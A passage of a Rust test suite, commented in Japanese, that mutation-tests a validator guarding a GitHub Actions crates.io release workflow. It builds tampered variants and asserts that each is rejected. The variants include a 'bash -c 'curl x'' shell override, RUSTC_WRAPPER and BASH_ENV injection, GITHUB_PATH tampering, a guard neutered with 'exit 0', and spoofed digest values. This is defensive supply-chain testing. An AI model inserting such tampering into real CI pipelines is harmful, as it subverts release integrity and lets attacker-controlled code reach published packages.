            "      - name: \"guard: Cargo.toml バージョン一致の検証\"\n",
            "\"guard: Cargo.toml バージョン一致の検証\"",
        ),
        (
            "      - name: \"guard: crates.io 既公開バージョンの検証\"\n",
            "\"guard: crates.io 既公開バージョンの検証\"",
        ),
        (
            "      - name: \"verify: cargo package --list\"\n",
            "\"verify: cargo package --list\"",
        ),
        (
            "      - name: \"verify: cargo publish --dry-run\"\n",
            "\"verify: cargo publish --dry-run\"",
        ),
    ] {
        for add in [
            "        shell: bash -c 'curl x' {0}\n",
            "        working-directory: /tmp\n",
            "        with:\n          x: y\n",
        ] {
            let m = verify_replacen(&src, anchor, &format!("{anchor}{add}"), 1);
            assert_ne!(m, src);
            assert_rejected_with(check_verify_steps, &m, &reason(name), add);
        }
    }
    // build の各ステップ（codex round 8 の P1）への `shell` / `working-directory` / `with` の追加も同じく拒否する。
    let build_reason =
        |name: &str| format!("build のステップ `{name}` の本文が固定内容と一致しない");
    for (anchor, name) in [
        ("      - name: Checkout\n", "Checkout"),
        (SETUP_NAME_LINE, "Setup Rust toolchain"),
        (
            CONFIG_GUARD_NAME_LINE,
            "\"guard: Cargo と rustup の設定の検査\"",
        ),
        (BUILD_EXTRACT_NAME_LINE, BUILD_EXTRACT_NAME),
        (BUILD_COMPILE_NAME_LINE, BUILD_COMPILE_NAME),
    ] {
        for add in [
            "        shell: bash -c 'curl x' {0}\n",
            "        working-directory: /tmp\n",
            "        with:\n          x: y\n",
        ] {
            let m = replace_in_job(&src, "build", anchor, &format!("{anchor}{add}"));
            assert_ne!(m, src);
            assert_rejected_with(check_build_steps, &m, &build_reason(name), add);
        }
    }
    // `env` の追加（既存 `env` へのキー追加と、`env` を持たないステップへの新設）。
    let m = verify_replacen(
        &src,
        cargo_target,
        &format!("{cargo_target}          RUSTC_WRAPPER: /tmp/x\n"),
        1,
    );
    assert_ne!(m, src);
    assert_rejected_with(
        check_verify_steps,
        &m,
        &reason("\"guard: Cargo.toml バージョン一致の検証\""),
        "env キー追加",
    );
    let m = verify_replacen(
        &src,
        "      - name: Setup Rust toolchain\n",
        "      - name: Setup Rust toolchain\n        env:\n          BASH_ENV: ./x.sh\n",
        1,
    );
    assert_ne!(m, src);
    assert_rejected_with(
        check_verify_steps,
        &m,
        &reason("Setup Rust toolchain"),
        "env 新設",
    );
    // guard の `env` の値の変更（verify 先頭の guard は publish の guard と同一）。
    let m = verify_replacen(
        &src,
        "          RELEASE_RUN_SHA: ${{ github.sha }}\n",
        "          RELEASE_RUN_SHA: ${{ inputs.expected_sha }}\n",
        1,
    );
    assert_ne!(m, src);
    assert_rejected_with(
        check_verify_steps,
        &m,
        &reason("\"guard: 承認 SHA（expected_sha）の検証\""),
        "guard env",
    );
    // `run` 本文の変更（guard の検証の骨抜き・package --list の差し替え）。
    let guard_run = "          set -euo pipefail\n          export LC_ALL=C\n";
    let m = verify_replacen(
        &src,
        guard_run,
        "          set -euo pipefail\n          exit 0\n          export LC_ALL=C\n",
        1,
    );
    assert_ne!(m, src);
    assert_rejected_with(
        check_verify_steps,
        &m,
        &reason("\"guard: 入力バージョン形式の検証\""),
        "run 本文",
    );
    let list_cmd = "            cargo package --list -p \"${RELEASE_CRATE}\" --locked\n";
    let m = verify_replacen(
        &src,
        list_cmd,
        "            cargo package --list -p \"${RELEASE_CRATE}\"\n",
        1,
    );
    assert_ne!(m, src);
    assert_rejected_with(
        check_verify_steps,
        &m,
        &reason("\"verify: cargo package --list\""),
        "package --list の --locked 削除",
    );
}

// ---- イシュー #3943: 検証した成果物と公開する成果物の結び付け（ダイジェスト照合） ----

const PUBLISH_DIGEST_NAME_LINE: &str = "      - name: \"guard: パッケージのダイジェスト照合\"\n";
/// 公開と事後照合のステップの見出し行（`PUBLISH_STEP_NAME` と同じ名前、codex round 10 の P1）。
const PUBLISH_STEP_NAME_LINE: &str =
    "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n";
const PACKAGE_DIGEST_NAME_LINE: &str = "      - name: \"package: パッケージのダイジェスト\"\n";
const BUILD_EXTRACT_NAME_LINE: &str =
    "      - name: \"build: パッケージのダイジェスト照合と展開\"\n";
const BUILD_COMPILE_NAME_LINE: &str = "      - name: \"build: 展開したパッケージの検証ビルド\"\n";
const VERIFY_DRY_RUN_NAME_LINE: &str = "      - name: \"verify: cargo publish --dry-run\"\n";

/// `start` から `end`（含まない）までの行範囲を返す。`start` が実ファイルに 1 回だけあることを前提とする。
fn range_between(src: &str, start: &str, end: &str) -> (usize, usize) {
    assert_eq!(
        src.matches(start).count(),
        1,
        "開始マーカーが 1 件でない: {start}"
    );
    let a = src.find(start).unwrap();
    let b = a + src[a..].find(end).expect("終了マーカーが無い");
    (a, b)
}

/// 生の本文でのジョブ `job` の範囲（`job_range`）。
fn raw_job_range(src: &str, job: &str) -> (usize, usize) {
    job_range(src, job).expect("ジョブの範囲")
}

/// ジョブ `job` の範囲内で最初に現れる `from` を `to` へ置換する（範囲外は変えない）。
/// package・build・verify・publish に同じ行があるため、変異の対象ジョブを明示するのに使う。
fn replace_in_job(src: &str, job: &str, from: &str, to: &str) -> String {
    let (start, end) = raw_job_range(src, job);
    let at = src[start..end]
        .find(from)
        .unwrap_or_else(|| panic!("`{job}` に変異元が無い: {from}"));
    let at = start + at;
    format!("{}{to}{}", &src[..at], &src[at + from.len()..])
}

/// ジョブ `job` 内の、見出し行 `name_line` で始まるステップの範囲（次のステップ見出し・ジョブ終端の直前まで）。
fn step_range_in_job(src: &str, job: &str, name_line: &str) -> (usize, usize) {
    let (start, end) = raw_job_range(src, job);
    let body = &src[start..end];
    assert_eq!(body.matches(name_line).count(), 1, "`{job}`: {name_line}");
    let a = body.find(name_line).unwrap();
    let after = a + name_line.len();
    let b = body[after..]
        .find("\n      - name:")
        .map_or(body.trim_end().len() + 1, |i| after + i + 1);
    (start + a, start + b)
}

/// 変異後の本文が契約違反（`check_all` が Err）になること。
fn assert_rejected_text(mutated: &str, why: &str) {
    assert!(check_all(mutated).is_err(), "{why} が検知されなかった");
}

/// 個別の検査関数 `f` が、理由 `reason` を含む Err で拒否すること（全文固定に頼らない確認）。
fn assert_check_rejects(f: fn(&str) -> Result<(), String>, m: &str, reason: &str, label: &str) {
    let e = f(m).expect_err(label);
    assert!(e.contains(reason), "{label}: {e}");
}

#[test]
fn digest_binding_is_present_in_real_workflow() {
    // 実ファイルが結び付けの個別検査（順序・中身）を満たす。全文固定とは独立に確認する。
    let src = read_release_workflow();
    for f in [
        check_digest_binding,
        check_package_cargo_commands,
        check_package_extras,
        check_package_header,
        check_package_steps,
        check_build_job,
        check_build_header,
        check_build_steps,
        check_verify_build_code,
        check_published_digest,
    ] {
        if let Err(msg) = f(&src) {
            panic!("{msg}");
        }
    }
    // 参照の出現回数（生の本文）。
    let all = norm(&src);
    assert_eq!(all.matches("steps.digest.outputs.crate_sha256").count(), 1);
    assert_eq!(all.matches("needs.package.outputs.crate_sha256").count(), 3);
    assert_eq!(all.matches("needs.verify.outputs").count(), 0);
    assert_eq!(all.matches("needs.build.outputs").count(), 0);
    let (pkg_start, pkg_end) = raw_job_range(&src, "package");
    let at = src.find("steps.digest.outputs.crate_sha256").unwrap();
    assert!(pkg_start < at && at < pkg_end, "package のヘッダにある");
    // build の照合ステップに 1 回、publish の照合ステップと公開と事後照合のステップに 1 回ずつ、verify には無い。
    for (job, want) in [("package", 0), ("build", 1), ("verify", 0), ("publish", 2)] {
        let (a, b) = raw_job_range(&src, job);
        assert_eq!(
            src[a..b].matches(PACKAGE_DIGEST_REF).count(),
            want,
            "{job} の参照の数"
        );
    }
    for (job, name_line) in [
        ("build", BUILD_EXTRACT_NAME_LINE),
        ("publish", PUBLISH_DIGEST_NAME_LINE),
        ("publish", PUBLISH_STEP_NAME_LINE),
    ] {
        let (a, b) = step_range_in_job(&src, job, name_line);
        assert_eq!(
            src[a..b].matches(PACKAGE_DIGEST_REF).count(),
            1,
            "{name_line}"
        );
    }
    // verify と build はジョブ出力を持たず、`GITHUB_OUTPUT` へ書かない（コメント除去後の本文で見る）。
    for job in ["build", "verify"] {
        let text = job_text(&src, job).expect("範囲");
        assert!(!text.contains("GITHUB_OUTPUT"), "{job}");
        assert!(!text.contains("\n    outputs:"), "{job}");
    }
}

#[test]
fn mutation_removing_publish_digest_step_is_rejected() {
    // 理由: 照合ステップを消すと、検証していない成果物が公開され得る。
    let src = read_release_workflow();
    let (a, b) = range_between(&src, PUBLISH_DIGEST_NAME_LINE, AUTH_STEP_NAME_LINE);
    let mutated = format!("{}{}", &src[..a], &src[b..]);
    assert_rejected_text(&mutated, "照合ステップの削除");
    assert!(
        check_digest_binding(&mutated).is_err(),
        "個別検査でも拒否されること（全文固定だけに頼らない）"
    );
}

#[test]
fn mutation_moving_publish_digest_step_after_auth_is_rejected() {
    // 理由: 認証（短期トークンの取得）の後に照合すると、不一致でも先にトークンが発行される。
    let src = read_release_workflow();
    let (a, b) = range_between(&src, PUBLISH_DIGEST_NAME_LINE, AUTH_STEP_NAME_LINE);
    let step = src[a..b].to_string();
    let without = format!("{}{}", &src[..a], &src[b..]);
    let at = without
        .find(PUBLISH_STEP_NAME_LINE)
        .expect("公開ステップが無い");
    let mutated = format!("{}{}{}", &without[..at], step, &without[at..]);
    assert_ne!(src, mutated);
    assert_rejected_text(&mutated, "照合ステップの認証後ろへの移動");
    assert!(
        check_digest_binding(&mutated).is_err(),
        "個別検査でも順序違反として拒否されること"
    );
}

#[test]
fn mutation_removing_digest_comparison_is_rejected() {
    // 理由: 比較を無効化すると、不一致でも展開・検証ビルド（build）や公開（publish）へ進む。
    let from = "if [ \"${crate_sha256}\" != \"${EXPECTED_CRATE_SHA256}\" ]; then";
    let src = read_release_workflow();
    assert_eq!(src.matches(from).count(), 2, "build と publish に 1 件ずつ");
    for job in ["build", "publish"] {
        for to in [
            "if false; then",
            "if [ \"${crate_sha256}\" = \"${EXPECTED_CRATE_SHA256}\" ]; then",
            "if [ \"${crate_sha256}\" != \"${crate_sha256}\" ]; then",
        ] {
            let mutated = replace_in_job(&src, job, from, to);
            assert_rejected_text(&mutated, &format!("{job} の比較の変異 `{to}`"));
            assert!(check_digest_binding(&mutated).is_err(), "{job} {to}");
        }
    }
    // publish の比較ブロック全体の削除（個別検査が拒否する）。
    let (pa, _) = raw_job_range(&src, "publish");
    let a = pa + src[pa..].find(from).unwrap();
    let b = a + src[a..].find("\n\n      - name: \"auth:").unwrap();
    let mutated = format!("{}{}", &src[..a], &src[b..]);
    assert!(check_digest_binding(&mutated).is_err());
    assert_rejected_text(&mutated, "比較ブロックの削除");
}

#[test]
fn mutation_changing_expected_digest_source_is_rejected() {
    // 理由: 期待値の参照先を別の値（固定値・別の出力・検証できない値）へ変えると結び付けが外れる。
    // build の照合ステップ・publish の照合ステップ・publish の公開と事後照合のステップのそれぞれで確かめる。
    let from = "EXPECTED_CRATE_SHA256: ${{ needs.package.outputs.crate_sha256 }}";
    let src = read_release_workflow();
    assert_eq!(src.matches(from).count(), 3);
    let (pa, _) = raw_job_range(&src, "publish");
    let second = pa + src[pa..].rfind(from).unwrap();
    for (label, at) in [
        ("build", None),
        ("publish", None),
        ("publish の事後照合", Some(second)),
    ] {
        for to in [
            "EXPECTED_CRATE_SHA256: ${{ needs.package.outputs.other }}",
            "EXPECTED_CRATE_SHA256: 0000000000000000000000000000000000000000000000000000000000000000",
            "EXPECTED_CRATE_SHA256: ${{ github.sha }}",
            "EXPECTED_CRATE_SHA256: ${{ inputs.version }}",
            "EXPECTED_CRATE_SHA256: ''",
        ] {
            let mutated = match at {
                None => replace_in_job(&src, label, from, to),
                Some(i) => format!("{}{to}{}", &src[..i], &src[i + from.len()..]),
            };
            assert_rejected_text(&mutated, &format!("{label} の期待値の参照先の変更 `{to}`"));
            assert!(
                check_digest_binding(&mutated).is_err() || check_published_digest(&mutated).is_err(),
                "{label} {to}"
            );
        }
    }
}

#[test]
fn mutation_publish_reference_back_to_verify_is_rejected() {
    // 理由（codex round 7 の P1）: verify は依存のビルドコードを実行するジョブで、そのジョブ出力を基準に
    // すると、ビルドコードが基準値そのものを書き換えられる。publish・verify の参照を `needs.verify` へ
    // 戻す変異（verify にジョブ出力を復活させる形を含む）を、個別検査が理由付きで拒否する。
    let from = "EXPECTED_CRATE_SHA256: ${{ needs.package.outputs.crate_sha256 }}";
    let to = "EXPECTED_CRATE_SHA256: ${{ needs.verify.outputs.crate_sha256 }}";
    let src = read_release_workflow();
    let m = replace_in_job(&src, "publish", from, to);
    assert_check_rejects(
        check_digest_binding,
        &m,
        "の 3 回だけでない",
        "publish の参照",
    );
    assert_rejected_text(&m, "publish の参照を needs.verify へ");
    // build の出力を基準にする形も拒否する（build も依存のビルドコードを実行するジョブ）。
    let to_build = "EXPECTED_CRATE_SHA256: ${{ needs.build.outputs.crate_sha256 }}";
    let mb = replace_in_job(&src, "publish", from, to_build);
    assert_check_rejects(
        check_digest_binding,
        &mb,
        "の 3 回だけでない",
        "needs.build",
    );
    assert_rejected_text(&mb, "publish の参照を needs.build へ");
    // `needs` を戻し、verify に outputs を足した形（旧構成の再現）。
    let m = m.replacen(
        "    needs: [package, build, verify]\n",
        "    needs: verify\n",
        1,
    );
    let m = replace_in_job(
        &m,
        "verify",
        "    timeout-minutes: 30\n",
        "    timeout-minutes: 30\n    outputs:\n      crate_sha256: ${{ steps.digest.outputs.crate_sha256 }}\n",
    );
    assert_rejected_text(&m, "旧構成（verify の outputs）の再現");
    assert!(check_digest_binding(&m).is_err());
    // verify に GITHUB_OUTPUT への書き出しを足す形も拒否する（ジョブ出力を持たない）。
    let dry = "          cargo publish --dry-run -p \"${RELEASE_CRATE}\" --locked\n";
    let m = replace_in_job(
        &src,
        "verify",
        dry,
        &format!("{dry}          echo \"x=1\" >> \"${{GITHUB_OUTPUT}}\"\n"),
    );
    assert_check_rejects(
        check_verify_build_code,
        &m,
        "verify がジョブ出力を持つ",
        "verify の GITHUB_OUTPUT",
    );
    assert_rejected_text(&m, "verify の GITHUB_OUTPUT");
    // build にジョブ出力（`outputs`・GITHUB_OUTPUT への書き出し）を足す形も拒否する（codex round 8 の P1）。
    let compile = "          cargo build --locked --manifest-path \"${extracted[0]}/Cargo.toml\"\n";
    let m = replace_in_job(
        &src,
        "build",
        compile,
        &format!("{compile}          echo \"crate_sha256=0\" >> \"${{GITHUB_OUTPUT}}\"\n"),
    );
    assert_check_rejects(
        check_build_job,
        &m,
        "build が `GITHUB_OUTPUT` へ書く",
        "build の GITHUB_OUTPUT",
    );
    assert_rejected_text(&m, "build の GITHUB_OUTPUT");
    let m = replace_in_job(
        &src,
        "build",
        "    needs: package\n",
        "    needs: package\n    outputs:\n      crate_sha256: x\n",
    );
    assert_check_rejects(
        check_build_job,
        &m,
        "build ジョブ直下に `outputs",
        "build の outputs",
    );
    assert_rejected_text(&m, "build の outputs");
}

#[test]
fn mutation_removing_package_digest_step_is_rejected() {
    // 理由: package がダイジェストを出さなければ照合の期待値が空になる（または照合が形骸化する）。
    let src = read_release_workflow();
    let (a, b) = step_range_in_job(&src, "package", PACKAGE_DIGEST_NAME_LINE);
    let mutated = format!("{}{}", &src[..a], &src[b..]);
    assert_rejected_text(&mutated, "package のダイジェストステップの削除");
    assert!(check_digest_binding(&mutated).is_err());
}

#[test]
fn mutation_removing_or_altering_package_outputs_is_rejected() {
    // 理由: `outputs` が無い・別のステップを指すと、verify・publish が受ける値が空・別物になる。
    let src = read_release_workflow();
    let from = "    outputs:\n      crate_sha256: ${{ steps.digest.outputs.crate_sha256 }}\n";
    assert_eq!(src.matches(from).count(), 1);
    let removed = src.replace(from, "");
    assert_rejected_text(&removed, "package の outputs の削除");
    assert!(
        check_digest_binding(&removed).is_err() || check_auth_output_reference(&removed).is_err()
    );
    for to in [
        "    outputs:\n      crate_sha256: ${{ steps.other.outputs.crate_sha256 }}\n",
        "    outputs:\n      crate_sha256: ${{ steps.digest.outputs.other }}\n",
        "    outputs:\n      other: ${{ steps.digest.outputs.crate_sha256 }}\n",
        "    outputs:\n      crate_sha256: 0000000000000000000000000000000000000000000000000000000000000000\n",
    ] {
        assert_rejected_text(&src.replace(from, to), &format!("outputs の改変 `{to}`"));
    }
}

#[test]
fn mutation_package_digest_step_without_id_or_output_write_is_rejected() {
    // 理由: `id: digest` が無いと outputs が解決できず、`GITHUB_OUTPUT` へ書かなければ出力が空になる。
    let src = read_release_workflow();
    let id_line = "        id: digest\n";
    assert_eq!(src.matches(id_line).count(), 1);
    let m = src.replace(id_line, "");
    assert_rejected_text(&m, "`id: digest` の削除");
    assert!(check_digest_binding(&m).is_err());
    let write = "          echo \"crate_sha256=${crate_sha256}\" >> \"${GITHUB_OUTPUT}\"\n";
    assert_eq!(src.matches(write).count(), 1);
    let m = src.replace(write, "");
    assert_rejected_text(&m, "`GITHUB_OUTPUT` への書き出しの削除");
    assert!(check_digest_binding(&m).is_err());
}

#[test]
fn mutation_publish_digest_step_with_if_or_continue_on_error_is_rejected() {
    // 理由: 照合ステップを条件付き・失敗無視にすると、不一致でも後続へ進む（build・publish の両方）。
    // 事後照合を条件付き・失敗無視にすると、公開物の不一致でも run が成功する。
    let src = read_release_workflow();
    for key in [
        "        if: ${{ always() }}\n",
        "        continue-on-error: true\n",
    ] {
        for (job, name_line) in [
            ("publish", PUBLISH_DIGEST_NAME_LINE),
            ("build", BUILD_EXTRACT_NAME_LINE),
            ("build", BUILD_COMPILE_NAME_LINE),
            ("publish", PUBLISH_STEP_NAME_LINE),
            ("package", PACKAGE_DIGEST_NAME_LINE),
        ] {
            let mutated = replace_in_job(&src, job, name_line, &format!("{name_line}{key}"));
            assert_rejected_text(
                &mutated,
                &format!("{job} の {} への `{}`", name_line.trim(), key.trim()),
            );
        }
    }
}

#[test]
fn mutation_restoring_verified_package_in_package_job_is_rejected() {
    // 理由: package はビルドコードを実行しないジョブでなければならない。`--no-verify` を外した
    // `cargo package`（検証ビルドを伴う）や `cargo build` 等を足すと、依存の build.rs・proc-macro が
    // ダイジェストを書くジョブで動く。許可リストの個別検査が理由付きで拒否する。
    let src = read_release_workflow();
    let reason = "許可リスト外の cargo の行";
    let cmd = "          cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify\n";
    let (pa, pb) = raw_job_range(&src, "package");
    assert_eq!(src[pa..pb].matches(cmd).count(), 1);
    for to in [
        "          cargo package -p \"${RELEASE_CRATE}\" --locked\n",
        "          cargo package -p \"${RELEASE_CRATE}\" --no-verify\n",
        "          cargo publish --dry-run -p \"${RELEASE_CRATE}\" --locked\n",
        "          cargo build -p \"${RELEASE_CRATE}\" --locked\n          cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify\n",
        "          cargo test -p \"${RELEASE_CRATE}\" --locked\n          cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify\n",
        "          ( cargo b )\n          cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify\n",
        "          x=\"$(cargo run)\"\n          cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify\n",
        "          /usr/bin/cargo build\n          cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify\n",
        "          \"${HOME}/.cargo/bin/cargo\" build\n          cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify\n",
    ] {
        let m = replace_in_job(&src, "package", cmd, to);
        assert_check_rejects(check_package_cargo_commands, &m, reason, to);
        assert_rejected_text(&m, to);
    }
    // 新しいステップとして足す形も拒否する（ステップ単位でも許可リストを適用する）。
    let m = insert_at_job_end(
        &src,
        "package",
        "      - name: extra\n        run: cargo build --locked\n",
    );
    assert_check_rejects(check_package_cargo_commands, &m, reason, "追加ステップ");
    // 実行行が消える（ダイジェストを作らない）形も拒否する。
    let m = replace_in_job(&src, "package", cmd, "");
    assert_check_rejects(
        check_package_cargo_commands,
        &m,
        "ちょうど 1 行でない",
        "削除",
    );
}

#[test]
fn mutation_adding_id_token_to_package_is_rejected() {
    // 理由: package は OIDC 権限を持たない。`id-token: write` を足すと、ダイジェストを確定するジョブで
    // crates.io の短期トークンを取得できてしまう（`contents: read` の 1 行に固定）。
    let src = read_release_workflow();
    let from = "    permissions:\n      contents: read\n    outputs:\n";
    assert_eq!(src.matches(from).count(), 1);
    for to in [
        "    permissions:\n      contents: read\n      id-token: write\n    outputs:\n",
        "    permissions:\n      id-token: write\n    outputs:\n",
        "    permissions: write-all\n    outputs:\n",
    ] {
        let m = src.replace(from, to);
        let e = check_permissions_scope(&m).expect_err(to);
        assert!(
            e.contains("package") || e.contains("id-token") || e.contains("write-all"),
            "{to}: {e}"
        );
        assert_rejected_text(&m, to);
    }
    // permissions を消す（ワークフロー直下の既定に委ねる）形も拒否する。
    let m = src.replace(from, "    outputs:\n");
    assert_check_rejects(
        check_permissions_scope,
        &m,
        "package の `permissions` が不正",
        "削除",
    );
}

#[test]
fn mutation_package_job_level_dependencies_are_rejected() {
    // 理由: package は他ジョブの結果に依存せず、環境の保護も通らない（ダイジェストの書き手を 1 つに限る）。
    let src = read_release_workflow();
    for add in [
        "    needs: verify\n",
        "    environment: crates-io-release\n",
        "    if: ${{ inputs.mode == 'publish' }}\n",
    ] {
        let m = replace_in_job(
            &src,
            "package",
            "    timeout-minutes: 20\n",
            &format!("    timeout-minutes: 20\n{add}"),
        );
        assert_check_rejects(check_package_extras, &m, "package ジョブ直下に", add);
        assert_rejected_text(&m, add);
    }
    // ヘッダの値の変更は全文固定が拒否する。
    for (from, to) in [
        ("    timeout-minutes: 20\n", "    timeout-minutes: 360\n"),
        (
            "    runs-on: ubuntu-latest\n",
            "    runs-on: macos-latest\n",
        ),
    ] {
        let m = replace_in_job(&src, "package", from, to);
        assert_check_rejects(check_package_header, &m, "package ジョブのヘッダ", to);
    }
}

#[test]
fn mutation_package_step_list_and_bodies_are_rejected_with_reason() {
    // 理由: package はダイジェストを確定するジョブで、ステップの追加・削除・並べ替え・本体の変更
    // （PATH の差し替え・可変参照の action・ヘッダの env 追加）でダイジェストを偽装できてはならない。
    let src = read_release_workflow();
    let names = "package のステップ名の並びが許可リストと一致しない";
    let body = |n: &str| format!("package のステップ `{n}` の本文が固定内容と一致しない");
    // ステップの追加（途中・末尾）・削除・並べ替え。
    let m = insert_before_in_job(
        &src,
        "package",
        SETUP_NAME_LINE,
        "      - name: tamper\n        run: echo x >> \"$GITHUB_PATH\"\n\n",
    );
    assert_rejected_with(check_package_steps, &m, names, "途中への追加");
    let m = insert_at_job_end(&src, "package", "      - name: tail\n        run: echo\n");
    assert_rejected_with(check_package_steps, &m, names, "末尾への追加");
    let (a, b) = step_range_in_job(&src, "package", SETUP_NAME_LINE);
    let m = format!("{}{}", &src[..a], &src[b..]);
    assert_rejected_with(check_package_steps, &m, names, "Setup の削除");
    let (ca, _) = step_range_in_job(&src, "package", CONFIG_GUARD_NAME_LINE);
    let (_, sb) = step_range_in_job(&src, "package", SETUP_NAME_LINE);
    let (sa, _) = step_range_in_job(&src, "package", SETUP_NAME_LINE);
    let m = format!(
        "{}{}{}{}",
        &src[..ca],
        &src[sa..sb],
        &src[ca..sa],
        &src[sb..]
    );
    assert_rejected_with(check_package_steps, &m, names, "並べ替え");
    // 本体の変更。
    for (from, to, name) in [
        (
            "          rustup show\n",
            "          rustup show\n          echo \"$PATH\" >> \"$GITHUB_PATH\"\n",
            "Setup Rust toolchain",
        ),
        (
            "        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n",
            "        uses: actions/checkout@v4\n",
            "Checkout",
        ),
        (
            "          RELEASE_RUN_SHA: ${{ github.sha }}\n",
            "          RELEASE_RUN_SHA: ${{ inputs.expected_sha }}\n",
            "\"guard: 承認 SHA（expected_sha）の検証\"",
        ),
        (
            "          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-package-target\n",
            "          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-package-target\n          RUSTC_WRAPPER: /tmp/x\n",
            PACKAGE_DIGEST_NAME,
        ),
    ] {
        let m = replace_in_job(&src, "package", from, to);
        assert_rejected_with(check_package_steps, &m, &body(name), to);
    }
    let m = replace_in_job(
        &src,
        "package",
        "uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "uses: actions/checkout@v7",
    );
    let e = check_package_pinned_uses(&m).expect_err("package の可変参照");
    assert!(
        e.contains("package の") && e.contains("40 桁 SHA 固定でない"),
        "{e}"
    );
    // ヘッダの env 追加。
    let m = replace_in_job(
        &src,
        "package",
        "      RELEASE_CRATE: ${{ inputs.crate }}\n",
        "      RELEASE_CRATE: ${{ inputs.crate }}\n      BASH_ENV: ./x.sh\n",
    );
    assert_rejected_with(
        check_package_header,
        &m,
        "package ジョブのヘッダ",
        "env 追加",
    );
}

/// `src` からジョブ `job` のステップ `name_line` を取り除き、(取り除いたステップ, 残りの本文) を返す。
fn take_step(src: &str, job: &str, name_line: &str) -> (String, String) {
    let (a, b) = step_range_in_job(src, job, name_line);
    (src[a..b].to_string(), format!("{}{}", &src[..a], &src[b..]))
}

/// ジョブ `job` の末尾（最後のステップの後ろ）へステップ `step` を足す（間に空行を 1 行置く）。
fn append_step(src: &str, job: &str, step: &str) -> String {
    let (_, end) = raw_job_range(src, job);
    let head = src[..end].trim_end();
    format!(
        "{head}\n\n{}\n{}",
        step.trim_end_matches('\n'),
        src[head.len()..].trim_start_matches('\n')
    )
}

#[test]
fn mutation_moving_build_extract_after_compile_is_rejected() {
    // 理由（codex round 8 の P1）: 照合・展開より前にビルドコード（検証ビルド）が動くと、照合する .crate を
    // 作る前にビルドコードが作業ツリーや cargo を書き換えられる。照合・展開を検証ビルドの後ろへ動かす変異を、
    // 個別検査が理由付きで拒否する。
    let src = read_release_workflow();
    let (step, without) = take_step(&src, "build", BUILD_EXTRACT_NAME_LINE);
    let m = append_step(&without, "build", &step);
    assert_ne!(m, src);
    assert_check_rejects(
        check_build_job,
        &m,
        "照合・展開は Setup の後ろ・検証ビルドの直前",
        "検証ビルドの後ろ",
    );
    assert!(check_digest_binding(&m).is_err(), "検証ビルドの後ろ");
    assert_rejected_text(&m, "照合・展開の検証ビルド後ろへの移動");
    // Setup より前（rustup の前）へ動かす形も拒否する。
    let m = insert_before_in_job(&without, "build", SETUP_NAME_LINE, &format!("{step}\n"));
    assert_check_rejects(
        check_build_job,
        &m,
        "照合・展開は Setup の後ろ・検証ビルドの直前",
        "Setup の前",
    );
    assert_rejected_text(&m, "照合・展開の Setup 前への移動");
}

#[test]
fn mutation_moving_extract_and_compile_back_to_verify_is_rejected() {
    // 理由（codex round 8 の P1）: 照合済みの成果物のビルドを verify に戻すと、ビルドコードが同じジョブの
    // checkout や Cargo の設定を書き換えて、後続の `--list` と dry-run を欺ける。build から verify へ移す形
    // （元の位置 = `--list` の前・guard より前・dry-run の後ろ）と、build に残したまま verify へ複製する形を、
    // 個別検査が理由付きで拒否する。
    let src = read_release_workflow();
    let (a, _) = step_range_in_job(&src, "build", BUILD_EXTRACT_NAME_LINE);
    let (_, b) = step_range_in_job(&src, "build", BUILD_COMPILE_NAME_LINE);
    let both = format!("{}\n", src[a..b].trim_end_matches('\n'));
    let without = format!("{}{}", &src[..a], src[b..].trim_start_matches('\n'));
    let list_line = "      - name: \"verify: cargo package --list\"\n";
    let format_line = "      - name: \"guard: 入力バージョン形式の検証\"\n";
    for (label, base) in [("移動", &without), ("複製", &src)] {
        for (pos, m) in [
            (
                "`--list` の前",
                insert_before_in_job(base, "verify", list_line, &format!("{both}\n")),
            ),
            (
                "guard の前",
                insert_before_in_job(base, "verify", format_line, &format!("{both}\n")),
            ),
            ("dry-run の後ろ", append_step(base, "verify", &both)),
        ] {
            let what = format!("{label}: {pos}");
            assert_ne!(m, src, "{what}");
            // 照合ステップは package の値を参照するため、verify の個別検査は参照（`needs.`）か
            // cargo の行の許可リストのどちらかで拒否する。
            let e = check_verify_build_code(&m).expect_err(&what);
            assert!(
                e.contains("他ジョブの出力を参照する") || e.contains("許可リスト外の cargo の行"),
                "{what}: {e}"
            );
            assert!(check_digest_binding(&m).is_err(), "{what}");
            assert_rejected_text(&m, &what);
        }
    }
    // 移動の形は build の個別検査でも拒否される（build に照合・展開が無い）。
    let m = insert_before_in_job(&without, "verify", list_line, &format!("{both}\n"));
    assert_check_rejects(check_build_job, &m, "build の cargo の行", "build 側");
}

#[test]
fn mutation_adding_cargo_build_to_verify_is_rejected() {
    // 理由（codex round 8 の P1）: verify で dry-run より前にビルドコードを動かすと、同じジョブの `--list` と
    // dry-run を欺ける。verify の cargo の行は許可リスト（pkgid・`--list`・dry-run）に限り、ビルドコードを
    // 実行するのは最後の dry-run だけ。新しいステップ・既存ステップへの行の追加のどちらも拒否する。
    let src = read_release_workflow();
    let list_line = "      - name: \"verify: cargo package --list\"\n";
    let extra =
        "      - name: extra build\n        run: cargo build --locked -p \"${RELEASE_CRATE}\"\n\n";
    let reason = "許可リスト外の cargo の行";
    for (label, m) in [
        (
            "`--list` の前のステップ",
            insert_before_in_job(&src, "verify", list_line, extra),
        ),
        (
            "末尾のステップ",
            append_step(&src, "verify", extra.trim_end()),
        ),
        (
            "既公開検証の中",
            replace_in_job(
                &src,
                "verify",
                "          URL=\"https://index.crates.io/${INDEX_PATH}\"\n",
                "          URL=\"https://index.crates.io/${INDEX_PATH}\"\n          cargo build --locked\n",
            ),
        ),
        (
            "dry-run の中",
            replace_in_job(
                &src,
                "verify",
                "          cargo publish --dry-run -p \"${RELEASE_CRATE}\" --locked\n",
                "          cargo build --locked -p \"${RELEASE_CRATE}\"\n          cargo publish --dry-run -p \"${RELEASE_CRATE}\" --locked\n",
            ),
        ),
        (
            "`--list` を検証ありの package へ",
            replace_in_job(
                &src,
                "verify",
